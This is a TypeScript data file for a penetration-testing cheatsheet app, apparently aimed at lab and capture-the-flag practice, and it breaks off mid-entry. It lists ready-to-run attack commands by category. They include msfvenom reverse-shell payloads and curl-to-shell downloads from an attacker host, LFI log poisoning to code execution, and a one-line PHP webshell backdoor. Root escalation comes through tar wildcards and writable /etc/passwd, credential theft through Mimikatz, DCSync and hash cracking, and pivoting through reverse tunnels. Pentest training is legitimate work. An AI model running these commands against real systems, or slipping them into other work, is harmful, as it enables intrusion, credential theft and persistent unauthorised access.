import { CheatsheetCommand } from '../types';

export const CHEATSHEET_CATEGORIES = [
  { id: 'all', name: 'All Categories', icon: 'Terminal' },
  { id: 'revshell', name: 'Reverse Shells Generator', icon: 'Radio' },
  { id: 'network', name: '01. Recon & Port Scanning', icon: 'Radar' },
  { id: 'web', name: '02. Web & Directory Fuzzing', icon: 'Globe' },
  { id: 'exploitation', name: '03. Exploitation & Payloads', icon: 'Zap' },
  { id: 'linux-privesc', name: '04. Linux PrivEsc & TTY', icon: 'Cpu' },
  { id: 'active-directory', name: '05. Windows & Active Directory', icon: 'ShieldAlert' },
  { id: 'pivoting', name: '06. Pivoting & Tunnels', icon: 'GitFork' },
  { id: 'file-transfer', name: '07. File Transfers', icon: 'ArrowDownUp' },
  { id: 'custom', name: 'My Custom Commands', icon: 'Bookmark' },
];

export const INITIAL_CHEATSHEET: CheatsheetCommand[] = [
  // =================== 01. NETWORK DISCOVERY & PORT SCANNING ===================
  {
    id: 'nmap-quick',
    title: 'Fast SYN Scan (Top 1000 Ports)',
    category: 'network',
    description: 'SYN scan of the top 1000 TCP ports with version detection and default scripts. A SYN scan needs root, hence sudo.',
    commandTemplate: 'sudo nmap -sS -sC -sV -Pn --min-rate 2000 -oN nmap_quick.txt {TARGET_IP}',
    tags: ['nmap', 'recon', 'scan', 'tcp'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'nmap-full',
    title: 'All-Port TCP Exhaustive Scan',
    category: 'network',
    description: 'Scan all 65,535 TCP ports at a high packet rate, saving output to all formats.',
    commandTemplate: 'nmap -p- -sC -sV -Pn --min-rate 3000 -oA nmap_full {TARGET_IP}',
    tags: ['nmap', 'all-ports', 'recon', 'full'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'nmap-udp',
    title: 'Top UDP Service Discovery Scan',
    category: 'network',
    description: 'Quick scan of the most common 20 UDP ports (SNMP, TFTP, DNS, NTP, DHCP).',
    commandTemplate: 'sudo nmap -sU --top-ports 20 -Pn --open -oN nmap_udp.txt {TARGET_IP}',
    tags: ['nmap', 'udp', 'snmp', 'recon'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'nmap-vuln',
    title: 'Nmap NSE Vulnerability Audit Scripts',
    category: 'network',
    description: "Runs the Nmap scripts that are in both the vuln and safe categories, so it skips intrusive checks. Drop \"and safe\" only on a lab box you may stress.",
    commandTemplate: 'nmap --script "vuln and safe" -Pn -oN nmap_vuln.txt {TARGET_IP}',
    tags: ['nmap', 'nse', 'cve', 'vuln'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'rustscan-turbo',
    title: 'RustScan Ultra-Fast Port Detection',
    category: 'network',
    description: 'Fast asynchronous port scanner piping discovered open ports directly into detailed Nmap.',
    commandTemplate: 'rustscan -a {TARGET_IP} -r 1-65535 --ulimit 5000 -- -sC -sV -oN rustscan.txt',
    tags: ['rustscan', 'fast', 'recon'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'masscan-rapid',
    title: 'Masscan High-Rate Subnet Sweeper',
    category: 'network',
    description: 'Blazing fast raw packet scanner across entire target subnet on default interface.',
    commandTemplate: 'sudo masscan -p1-65535 {TARGET_IP}/24 --rate=5000 -e {INTERFACE} -oL masscan.txt',
    tags: ['masscan', 'recon', 'cidr'],
    platform: 'Both',
    runsOn: 'attacker'
  },

  // =================== 02. WEB ENUMERATION & FUZZING ===================
  {
    id: 'ffuf-dir',
    title: 'ffuf Directory & Endpoint Fuzzing',
    category: 'web',
    description: 'High-speed directory enumeration with auto-calibrated filtering and extension recursion.',
    commandTemplate: 'ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -u http://{TARGET_IP}/FUZZ -e .php,.html,.txt,.bak,.js -ac -mc 200,301,302,403',
    tags: ['ffuf', 'web', 'fuzz', 'dir'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'ffuf-vhost',
    title: 'ffuf VHost / Virtual Subdomain Fuzzing',
    category: 'web',
    description: "Fuzz the Host header for virtual hosts. -ac filters the default response automatically; if results are noisy, note the size of a wrong answer and add -fs with it.",
    commandTemplate: "ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://{TARGET_IP} -H \"Host: FUZZ.{DOMAIN}\" -mc 200,301,302,403 -ac",
    tags: ['ffuf', 'vhost', 'subdomain', 'dns'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'ffuf-param',
    title: 'ffuf Parameter Discovery (GET/POST)',
    category: 'web',
    description: 'Fuzz hidden query parameters on target page.',
    commandTemplate: 'ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u "http://{TARGET_IP}/index.php?FUZZ=test" -ac',
    tags: ['ffuf', 'params', 'query'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'gobuster-dir',
    title: 'Gobuster Fast Directory Busting',
    category: 'web',
    description: 'Standard Go-based multithreaded directory search.',
    commandTemplate: 'gobuster dir -u http://{TARGET_IP}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,sh,json -t 40 -b 404',
    tags: ['gobuster', 'web', 'dir'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'feroxbuster-recurse',
    title: 'Feroxbuster Recursive Crawl & Fuzz',
    category: 'web',
    description: 'Deep Rust recursive crawler with smart 404 detection and auto-extract.',
    commandTemplate: 'feroxbuster -u http://{TARGET_IP}/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -x php,asp,aspx,jsp -d 2',
    tags: ['feroxbuster', 'recursive', 'crawler'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'nikto-scan',
    title: 'Nikto Web Server Misconfiguration Audit',
    category: 'web',
    description: 'Exhaustive web server check for outdated components, index files, and CGI leaks.',
    commandTemplate: 'nikto -h http://{TARGET_IP} -Tuning 123bde -o nikto_{TARGET_IP}.html -Format htm',
    tags: ['nikto', 'web', 'misconfig'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'wpscan-full',
    title: 'WPScan WordPress Enumeration & Attack',
    category: 'web',
    description: 'Enumerate vulnerable plugins, themes, and usernames on WordPress sites.',
    commandTemplate: 'wpscan --url http://{TARGET_IP}/ --enumerate ap,at,u,cb --plugins-detection aggressive',
    tags: ['wpscan', 'wordpress', 'cms'],
    platform: 'Both',
    runsOn: 'attacker'
  },

  // =================== 03. EXPLOITATION & PAYLOADS ===================
  {
    id: 'sqlmap-auto',
    title: 'SQLmap Automated Injection & Database Dump',
    category: 'exploitation',
    description: 'Batch automated SQL injection extraction with risk and level escalation.',
    commandTemplate: 'sqlmap -u "http://{TARGET_IP}/item.php?id=1" --batch --random-agent --level=3 --risk=2 --dbs',
    tags: ['sqlmap', 'sqli', 'database', 'dump'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'sqlmap-post',
    title: 'SQLmap Target Saved HTTP Request File',
    category: 'exploitation',
    description: 'Pass raw saved Burp Suite POST request file to extract DB tables.',
    commandTemplate: 'sqlmap -r request.txt -p username --batch --current-db --dump',
    tags: ['sqlmap', 'burp', 'post', 'sqli'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'lfi-filter-wrapper',
    title: 'PHP Filter Base64 LFI Wrapper',
    category: 'exploitation',
    description: 'Read source code of PHP scripts through base64 conversion filter.',
    commandTemplate: 'http://{TARGET_IP}/index.php?page=php://filter/convert.base64-encode/resource=config.php',
    tags: ['lfi', 'php-filter', 'source-leak'],
    platform: 'Linux',
    runsOn: 'attacker'
  },
  {
    id: 'lfi-proc-self-environ',
    title: 'LFI to RCE via Apache /proc/self/environ',
    category: 'exploitation',
    description: 'Inject User-Agent payload into environment file for code execution.',
    commandTemplate: 'curl -s -H "User-Agent: <?php system(\'id\'); ?>" "http://{TARGET_IP}/view.php?file=/proc/self/environ"',
    tags: ['lfi', 'rce', 'proc'],
    platform: 'Linux',
    runsOn: 'attacker'
  },
  {
    id: 'msfvenom-elf-rev',
    title: "msfvenom Linux x64 Stageless Reverse Shell ELF",
    category: 'exploitation',
    description: "Build a standalone ELF reverse shell for x64 Linux. Stageless, so a plain nc listener catches it.",
    commandTemplate: 'msfvenom -p linux/x64/shell_reverse_tcp LHOST={LHOST} LPORT={LPORT} -f elf -o shell.elf',
    tags: ['msfvenom', 'payload', 'elf', 'linux'],
    platform: 'Linux',
    runsOn: 'attacker'
  },
  {
    id: 'msfvenom-windows-exe',
    title: 'msfvenom Windows x64 Reverse Meterpreter EXE',
    category: 'exploitation',
    description: "Build a Windows x64 Meterpreter EXE. Meterpreter is staged: catch it with msfconsole exploit/multi/handler using the same payload, not nc.",
    commandTemplate: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={LHOST} LPORT={LPORT} -f exe -o payload.exe',
    tags: ['msfvenom', 'meterpreter', 'exe', 'windows'],
    platform: 'Windows',
    runsOn: 'attacker'
  },

  // =================== 04. LINUX PRIVILEGE ESCALATION ===================
  {
    id: 'tty-upgrade-python',
    title: 'TTY Interactive Shell Stabilization (Python + stty)',
    category: 'linux-privesc',
    description: 'Upgrade dumb reverse shell to fully interactive pseudo-terminal with tab completion and arrow keys.',
    commandTemplate: "# In the reverse shell on the target:\npython3 -c 'import pty; pty.spawn(\"/bin/bash\")'\n\n# Press Ctrl+Z, then on your machine:\nstty raw -echo; fg\n\n# Back in the target shell:\nexport TERM=xterm-256color\nstty rows 38 columns 140",
    tags: ['tty', 'pty', 'shell-upgrade', 'stty'],
    platform: 'Linux'
  },
  {
    id: 'linpeas-fast',
    title: 'LinPEAS Direct Memory Execution',
    category: 'linux-privesc',
    description: 'Download and execute LinPEAS directly in bash memory without writing to disk.',
    commandTemplate: 'curl -L http://{LHOST}:8000/linpeas.sh | sh',
    tags: ['linpeas', 'privesc', 'automated', 'curl'],
    platform: 'Linux',
    runsOn: 'target'
  },
  {
    id: 'suid-find',
    title: 'SUID Binaries Exhaustive Discovery',
    category: 'linux-privesc',
    description: "List every file with the SUID bit set. Permission errors are hidden.",
    commandTemplate: 'find / -perm -4000 -type f -exec ls -la {} 2>/dev/null \\;',
    tags: ['suid', 'privesc', 'find'],
    platform: 'Linux',
    runsOn: 'target'
  },
  {
    id: 'linux-capabilities',
    title: 'Linux Binary Capabilities (`getcap`) Audit',
    category: 'linux-privesc',
    description: 'Check binaries granted dangerous capabilities like cap_setuid or cap_dac_read_search.',
    commandTemplate: 'getcap -r / 2>/dev/null',
    tags: ['capabilities', 'getcap', 'privesc'],
    platform: 'Linux',
    runsOn: 'target'
  },
  {
    id: 'sudo-check',
    title: 'Sudo Privileges Inspection (`sudo -l`)',
    category: 'linux-privesc',
    description: 'Check current user sudo permissions without or with password.',
    commandTemplate: 'sudo -l',
    tags: ['sudo', 'privesc', 'gtfobins'],
    platform: 'Linux',
    runsOn: 'target'
  },
  {
    id: 'internal-ports-ss',
    title: 'Internal Loopback Services & Listening Ports',
    category: 'linux-privesc',
    description: 'Identify services running locally on 127.0.0.1 not exposed on external interfaces.',
    commandTemplate: 'ss -tulpn | grep LISTEN',
    tags: ['ports', 'network', 'internal', 'localhost'],
    platform: 'Linux',
    runsOn: 'target'
  },
  {
    id: 'crontab-discovery',
    title: 'Crontabs & Scheduled System Jobs',
    category: 'linux-privesc',
    description: "Read the system crontab, the cron.* folders and the per-user crontab folder. Use pspy to catch jobs you cannot read.",
    commandTemplate: 'cat /etc/crontab /etc/cron.*/* 2>/dev/null; ls -la /var/spool/cron/crontabs/',
    tags: ['cron', 'scheduled-tasks', 'privesc'],
    platform: 'Linux',
    runsOn: 'target'
  },

  // =================== 05. WINDOWS & ACTIVE DIRECTORY ===================
  {
    id: 'bloodhound-sharphound',
    title: 'SharpHound AD Collector Execution',
    category: 'active-directory',
    description: 'Collect all Active Directory objects, trusts, ACLs, and sessions into zip archive.',
    commandTemplate: '.\\SharpHound.exe -c All,GPOLocalGroup --zipfilename htb_ad.zip',
    tags: ['bloodhound', 'sharphound', 'ad', 'collector'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'powerview-enum',
    title: 'PowerView Domain & User Recon',
    category: 'active-directory',
    description: 'Import PowerView and list domain controllers, domain users, and admin groups.',
    commandTemplate: 'powershell -ep bypass\nImport-Module .\\PowerView.ps1\nGet-DomainUser -SPN | select samaccountname,serviceprincipalname\nGet-DomainGroupMember -Identity "Domain Admins"',
    tags: ['powerview', 'active-directory', 'kerberoasting'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'impacket-getuserspns',
    title: 'Impacket GetUserSPNs (Kerberoasting)',
    category: 'active-directory',
    description: 'Request Kerberos TGS tickets for accounts with SPNs and output format for Hashcat / John.',
    commandTemplate: "impacket-GetUserSPNs {DOMAIN}/{USER}:{PASSWORD} -dc-ip {TARGET_IP} -request -outputfile hashes.kerberoast",
    tags: ['impacket', 'kerberoast', 'spn', 'tgs'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'impacket-secretsdump',
    title: 'Impacket SecretsDump (NTDS.dit & SAM Dumps)',
    category: 'active-directory',
    description: 'DCSync entire domain credentials directly over RPC using domain admin account.',
    commandTemplate: 'impacket-secretsdump {DOMAIN}/{USER}:{PASSWORD}@{TARGET_IP} -just-dc-ntlm',
    tags: ['impacket', 'secretsdump', 'dcsync', 'ntds'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'evil-winrm-connect',
    title: 'Evil-WinRM Remote PowerShell Access',
    category: 'active-directory',
    description: "Connect to Windows over WinRM (5985) with a password. For pass-the-hash use -H with the NT hash instead of -p.",
    commandTemplate: "evil-winrm -i {TARGET_IP} -u {USER} -p \"{PASSWORD}\"",
    tags: ['evil-winrm', 'winrm', 'shell', 'pth'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'netexec-smb',
    title: 'NetExec / CrackMapExec Domain Sweep',
    category: 'active-directory',
    description: 'Check SMB credentials validity, local admin status (Pwn3d!), and password policies.',
    commandTemplate: 'nxc smb {TARGET_IP} -u {USER} -p "{PASSWORD}" --shares',
    tags: ['netexec', 'cme', 'smb', 'shares'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'mimikatz-sekurlsa',
    title: 'Mimikatz LogonPasswords LSASS Dump',
    category: 'active-directory',
    description: 'Dump plaintext passwords and NTLM hashes from memory of LSASS process.',
    commandTemplate: 'privilege::debug\nsekurlsa::logonpasswords\nlsadump::sam\nlsadump::lsa /patch',
    tags: ['mimikatz', 'lsass', 'hashes', 'privesc'],
    platform: 'Windows',
    runsOn: 'target'
  },

  // =================== 06. PIVOTING & TUNNELING ===================
  {
    id: 'chisel-server',
    title: 'Chisel Attacker Reverse Tunnel Server',
    category: 'pivoting',
    description: "Start the Chisel server on your machine in reverse mode. Port 8001 keeps it clear of a Python web server on 8000.",
    commandTemplate: "./chisel server -p 8001 --reverse",
    tags: ['chisel', 'pivot', 'socks5', 'tunnel'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'chisel-client',
    title: 'Chisel Victim Reverse Socks Pivot',
    category: 'pivoting',
    description: "Run on the pivot host: connects back to your server and opens a SOCKS5 proxy on your machine at 127.0.0.1:1080 (use it with proxychains).",
    commandTemplate: "./chisel client {LHOST}:8001 R:socks",
    tags: ['chisel', 'pivot', 'socks', 'tunnel'],
    platform: 'Both',
    runsOn: 'target'
  },
  {
    id: 'ssh-dynamic-socks',
    title: 'SSH Dynamic Port Forwarding (SOCKS5)',
    category: 'pivoting',
    description: 'Open a local SOCKS5 proxy on port 1080 routed through target SSH host.',
    commandTemplate: 'ssh -D 1080 -f -C -q -N {USER}@{TARGET_IP}',
    tags: ['ssh', 'socks5', 'proxychains', 'pivot'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'ssh-local-forward',
    title: 'SSH Local Port Forwarding (-L)',
    category: 'pivoting',
    description: 'Forward target internal port (e.g. 8443) to local port 9999 on attacker machine.',
    commandTemplate: 'ssh -L 9999:127.0.0.1:8443 {USER}@{TARGET_IP} -N',
    tags: ['ssh', 'local-forward', 'tunnel'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'ligolo-ng-setup',
    title: 'Ligolo-ng High-Performance TUN Interface Pivot',
    category: 'pivoting',
    description: "Route a whole internal subnet through the pivot host as if you were on it, so nmap and other tools work without proxychains. Commands are for ligolo-ng v0.6 or newer. Replace 172.16.1.0/24 with the subnet you see in `ip a` (or `ipconfig`) on the pivot host.",
    commandTemplate: "# On your machine (the proxy creates the TUN interface itself):\nsudo ./proxy -selfcert -laddr 0.0.0.0:11601\n\n# On the pivot host (agent.exe on Windows):\n./agent -connect {LHOST}:11601 -ignore-cert\n\n# In the proxy console:\nsession\ninterface_create --name ligolo\ninterface_add_route --name ligolo --route 172.16.1.0/24\ntunnel_start --tun ligolo",
    tags: ['ligolo', 'tun', 'fast-pivot', 'vpn'],
    platform: 'Both'
  },
  {
    id: 'socat-port-relay',
    title: 'Socat Bi-directional Port Relay',
    category: 'pivoting',
    description: 'Redirect traffic hitting port 8080 on compromised host straight to attacker listener.',
    commandTemplate: 'socat TCP-LISTEN:8080,fork,reuseaddr TCP:{LHOST}:{LPORT}',
    tags: ['socat', 'relay', 'pivot', 'port-forward'],
    platform: 'Both',
    runsOn: 'target'
  },

  // =================== 07. FILE TRANSFERS ===================
  {
    id: 'python-http-server',
    title: 'Python 3 Quick HTTP Server',
    category: 'file-transfer',
    description: 'Spawn quick HTTP file hosting server on attacker machine on port 8000.',
    commandTemplate: 'python3 -m http.server 8000',
    tags: ['python', 'http', 'download'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'powershell-webrequest',
    title: 'PowerShell In-Memory Download & Execute',
    category: 'file-transfer',
    description: "Download a file from your HTTP server to the Windows target. It is saved to disk, not run in memory.",
    commandTemplate: 'powershell -c "Invoke-WebRequest -Uri http://{LHOST}:8000/shell.exe -OutFile C:\\Windows\\Temp\\shell.exe"',
    tags: ['powershell', 'iwr', 'download', 'windows'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'certutil-download',
    title: 'Certutil.exe Windows Native File Fetcher',
    category: 'file-transfer',
    description: 'Use built-in Windows certutil utility to download files bypassing standard restrictions.',
    commandTemplate: "certutil -urlcache -split -f http://{LHOST}:8000/payload.exe C:\\Windows\\Temp\\payload.exe",
    tags: ['certutil', 'lolbas', 'windows', 'download'],
    platform: 'Windows',
    runsOn: 'target'
  },
  {
    id: 'impacket-smbserver',
    title: 'Impacket SMB Server File Share',
    category: 'file-transfer',
    description: "Share the current folder over SMB with a username and password. Windows 10 and later refuse guest access to SMB shares, so connect with these credentials.",
    commandTemplate: "sudo impacket-smbserver share $(pwd) -smb2support -username zb -password zb",
    tags: ['impacket', 'smb', 'transfer'],
    platform: 'Both',
    runsOn: 'attacker'
  },

  // =================== ADDITIONAL RECON & NETWORK DISCOVERY ===================
  {
    id: 'snmpwalk-public',
    title: 'SNMPwalk v2c Community Enumeration',
    category: 'network',
    description: 'Query SNMP management information base using default public community string.',
    commandTemplate: 'snmpwalk -v 2c -c public {TARGET_IP}',
    tags: ['snmp', 'recon', 'udp'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'onesixtyone-brute',
    title: 'onesixtyone SNMP Community String Brute',
    category: 'network',
    description: 'Rapidly brute-force SNMP community strings from wordlist against target host.',
    commandTemplate: 'onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt {TARGET_IP}',
    tags: ['snmp', 'bruteforce', 'recon'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'rpcclient-null',
    title: 'rpcclient Anonymous / Null Session User Enum',
    category: 'network',
    description: 'Establish null session to RPC endpoint and list domain users, groups, and password policy.',
    commandTemplate: "rpcclient -U \"\" -N {TARGET_IP} -c \"enumdomusers; querydispinfo; enumdomgroups; getdompwinfo\"",
    tags: ['rpc', 'null-session', 'smb', 'active-directory'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'smbmap-guest',
    title: 'SMBMap Anonymous / Guest Share Check',
    category: 'network',
    description: 'Check SMB permissions across all shares anonymously without credentials.',
    commandTemplate: 'smbmap -H {TARGET_IP} -u "" -p ""',
    tags: ['smb', 'smbmap', 'shares', 'recon'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'dig-axfr',
    title: 'DNS Zone Transfer (AXFR) Audit',
    category: 'network',
    description: 'Attempt full DNS zone transfer from target nameserver to expose all subdomains.',
    commandTemplate: 'dig axfr @{TARGET_IP} {DOMAIN}',
    tags: ['dns', 'axfr', 'zone-transfer', 'recon'],
    platform: 'Both',
    runsOn: 'attacker'
  },

  // =================== ADDITIONAL WEB ENUMERATION & EXPLOITATION ===================
  {
    id: 'sqlmap-risk',
    title: 'SQLmap Heavy Injection Probe (Risk 3 / Level 5)',
    category: 'web',
    description: 'High-potency SQL injection test checking all HTTP headers, cookies, and injection boundaries.',
    commandTemplate: 'sqlmap -u "http://{TARGET_IP}/page?id=1" --batch --risk=3 --level=5 --threads=4 --dbs',
    tags: ['sqlmap', 'sqli', 'web', 'advanced'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'jwt-crack',
    title: 'JWT Secret Key HMAC-SHA256 Cracking',
    category: 'web',
    description: 'Crack HS256 signed JSON Web Token secrets offline using rockyou wordlist.',
    commandTemplate: 'hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt',
    tags: ['jwt', 'hashcat', 'crypto', 'web'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'graphql-introspection',
    title: 'GraphQL Schema Introspection Query',
    category: 'web',
    description: 'Query GraphQL endpoint for full type schema, queries, mutations, and hidden fields.',
    commandTemplate: 'curl -s -X POST -H "Content-Type: application/json" -d \'{"query":"{__schema{types{name,fields{name}}}}"}\' http://{TARGET_IP}/graphql | jq .',
    tags: ['graphql', 'api', 'introspection', 'web'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'git-dump',
    title: 'Exposed .git Source Code Extraction',
    category: 'web',
    description: 'Dump full repository commits and source code from misconfigured public /.git/ directory.',
    commandTemplate: 'git-dumper http://{TARGET_IP}/.git/ ./git-dump',
    tags: ['git', 'source-leak', 'git-dumper', 'web'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'lfi-log-poison',
    title: 'LFI Log Poisoning via User-Agent',
    category: 'web',
    description: 'Inject PHP execution payload into web server access log, then include via LFI.',
    commandTemplate: 'curl -s -A "<?php system(\\$_GET[\'cmd\']); ?>" http://{TARGET_IP}/ && curl "http://{TARGET_IP}/index.php?page=/var/log/apache2/access.log&cmd=id"',
    tags: ['lfi', 'rce', 'log-poisoning', 'apache'],
    platform: 'Linux',
    runsOn: 'attacker'
  },

  // =================== ADDITIONAL EXPLOITATION & CRACKING ===================
  {
    id: 'hashcat-ntlm',
    title: 'Hashcat NTLM Hashes (Mode 1000)',
    category: 'exploitation',
    description: 'High-speed GPU cracking of Windows NTLM hashes dumped from SAM or NTDS.dit.',
    commandTemplate: 'hashcat -m 1000 ntlm.hashes /usr/share/wordlists/rockyou.txt -O',
    tags: ['hashcat', 'ntlm', 'cracking', 'windows'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'hashcat-sha512',
    title: 'Hashcat Linux /etc/shadow Hashes (Mode 1800)',
    category: 'exploitation',
    description: 'Crack SHA512crypt ($6$) passwords dumped from Linux /etc/shadow.',
    commandTemplate: 'hashcat -m 1800 shadow.hashes /usr/share/wordlists/rockyou.txt -O',
    tags: ['hashcat', 'shadow', 'sha512', 'linux'],
    platform: 'Linux',
    runsOn: 'attacker'
  },
  {
    id: 'hashcat-kerberoast',
    title: 'Hashcat Kerberos 5 TGS (Mode 13100)',
    category: 'exploitation',
    description: 'Crack Kerberoasted Service Principal Name tickets to reveal service account passwords.',
    commandTemplate: 'hashcat -m 13100 kerberoast.hashes /usr/share/wordlists/rockyou.txt -O',
    tags: ['hashcat', 'kerberoast', 'tgs', 'active-directory'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'hashcat-asrep',
    title: 'Hashcat Kerberos 5 AS-REP (Mode 18200)',
    category: 'exploitation',
    description: 'Crack AS-REP hashes captured for accounts with Kerberos preauthentication disabled.',
    commandTemplate: 'hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt -O',
    tags: ['hashcat', 'asrep', 'kerberos', 'active-directory'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'hydra-ssh',
    title: 'Hydra Multi-Threaded SSH Brute Force',
    category: 'exploitation',
    description: 'Brute-force SSH service credentials using rockyou password list.',
    commandTemplate: 'hydra -l {USER} -P /usr/share/wordlists/rockyou.txt {TARGET_IP} ssh -t 4',
    tags: ['hydra', 'ssh', 'bruteforce'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'hydra-http-post',
    title: 'Hydra Web Login Form Brute Force',
    category: 'exploitation',
    description: 'Target HTTP POST web login endpoint with username and password dictionary.',
    commandTemplate: "hydra -l {USER} -P /usr/share/wordlists/rockyou.txt {TARGET_IP} http-post-form \"/login:username=^USER^&password=^PASS^:F=Invalid credentials\"",
    tags: ['hydra', 'http', 'web', 'bruteforce'],
    platform: 'Both',
    runsOn: 'attacker'
  },
  {
    id: 'php-mini-webshell',
    title: 'Minimal PHP Single-Line Backdoor',
    category: 'exploitation',
    description: 'Lightweight PHP command execution backdoor for quick web root persistence.',
    commandTemplate: 'echo \'<?php system($_GET["cmd"]); ?>\' > shell.php',
    tags: ['webshell', 'php', 'backdoor'],
    platform: 'Linux',
    runsOn: 'attacker'
  },
  {
    id: 'cmd-injection-space-bypass',
    title: 'Command Injection Space Filter Bypass ($IFS)',
    category: 'exploitation',
    description: 'Bypass space character filtering in vulnerable web commands using bash internal field separator.',
    commandTemplate: 'cat$IFS/etc/passwd',
    tags: ['cmd-injection', 'bypass', 'filter', 'linux'],
    platform: 'Linux'
  },

  // =================== ADDITIONAL LINUX PRIVESC ===================
  {
    id: 'tar-wildcard-privesc',
    title: 'Tar Wildcard Injection Cronjob Exploit',
    category: 'linux-privesc',
    description: "When a root cron job runs `tar` with a wildcard in a folder you can write to, file names become tar options. This makes a SUID copy of bash at /tmp/rb once the job runs; then start it with /tmp/rb -p.",
    commandTemplate: "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > /var/backup/root.sh && touch /var/backup/--checkpoint=1 && touch \"/var/backup/--checkpoint-action=exec=sh root.sh\"",
    tags: ['tar', 'wildcard', 'cron', 'privesc'],
    platform: 'Linux',
    runsOn: 'target'
  },
  {
    id: 'nfs-no-root-squash',
    title: 'NFS no_root_squash SUID Binary Exploit',
    category: 'linux-privesc',
    description: "With no_root_squash, files root writes on the share stay root-owned. Copy the target's own bash onto the share, make it SUID as root from your machine, then run it on the target. Replace /share with the export from `showmount -e`.",
    commandTemplate: "# On your machine (as root):\nshowmount -e {TARGET_IP}\nsudo mount -t nfs {TARGET_IP}:/share /mnt\n\n# On the target (as your user), inside the exported folder:\ncp /bin/bash /share/rootbash\n\n# On your machine (as root):\nsudo chown root:root /mnt/rootbash && sudo chmod +s /mnt/rootbash\n\n# On the target:\n/share/rootbash -p",
    tags: ['nfs', 'no-root-squash', 'suid', 'privesc'],
    platform: 'Linux'
  },
  {
    id: 'docker-container-escape',
    title: 'Docker Host Root Filesystem Mount Escape',
    category: 'linux-privesc',
    description: 'Spawn privileged docker container mounting host root filesystem to /host.',
    commandTemplate: 'docker run -v /:/host -it alpine chroot /host /bin/bash',
    tags: ['docker', 'escape', 'container', 'privesc'],
    platform: 'Linux',
    runsOn: 'target'
  },
  {
    id: 'pspy-process-sniff',
    title: 'pspy Snooping Scheduled System Processes',
    category: 'linux-privesc',
    description: 'Monitor running processes without root permissions to discover transient cronjobs and arguments.',
    commandTemplate: './pspy64 -pf -i 1000',
    tags: ['pspy', 'cron', 'monitoring', 'privesc'],
    platform: 'Linux',
    runsOn: 'target'
  },
  {
    id: 'writable-passwd-root',
    title: 'Writable /etc/passwd New Root User Injection',
    category: 'linux-privesc',
    description: "Append a UID 0 user `zb` with password `zerobox` to a writable /etc/passwd, then switch to it.",
    commandTemplate: "echo \"zb:$(openssl passwd -1 -salt zb zerobox):0:0:root:/root:/bin/bash\" >> /etc/passwd && su zb",
    tags: ['passwd', 'root', 'misconfig', 'privesc'],
    platform: 'Linux',
    runsOn: 'target'
  },

  // =================== ADDITIONAL WINDOWS & ACTIVE DIRECTORY ===================
  {
    id: 'impacket-getnpusers',
    title: 'Impacket GetNPUsers (AS-REP Roasting)',
    category: 'active-directory',
    description: 'Query users with DONT_REQ_PREAUTH set to retrieve crackable Kerberos AS-REP hashes without creds.',
    commandTemplate: "impacket-GetNPUsers {DOMAIN}/ -usersfile users.txt -dc-ip {TARGET_IP} -format hashcat -outputfile asreproast.hashes",
    tags: ['impacket', 'asrep', 'kerberos', 'active-directory'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'certipy-find',
    title: 'Certipy AD CS Vulnerable Template Enumeration',
    category: 'active-directory',
    description: 'Find vulnerable Active Directory Certificate Services templates (ESC1-ESC13).',
    commandTemplate: "certipy find -u {USER}@{DOMAIN} -p \"{PASSWORD}\" -dc-ip {TARGET_IP} -vulnerable -stdout",
    tags: ['certipy', 'adcs', 'certificates', 'active-directory'],
    platform: 'Windows',
    runsOn: 'attacker'
  },
  {
    id: 'certipy-req-esc1',
    title: 'Certipy ESC1 Administrator Impersonation',
    category: 'active-directory',
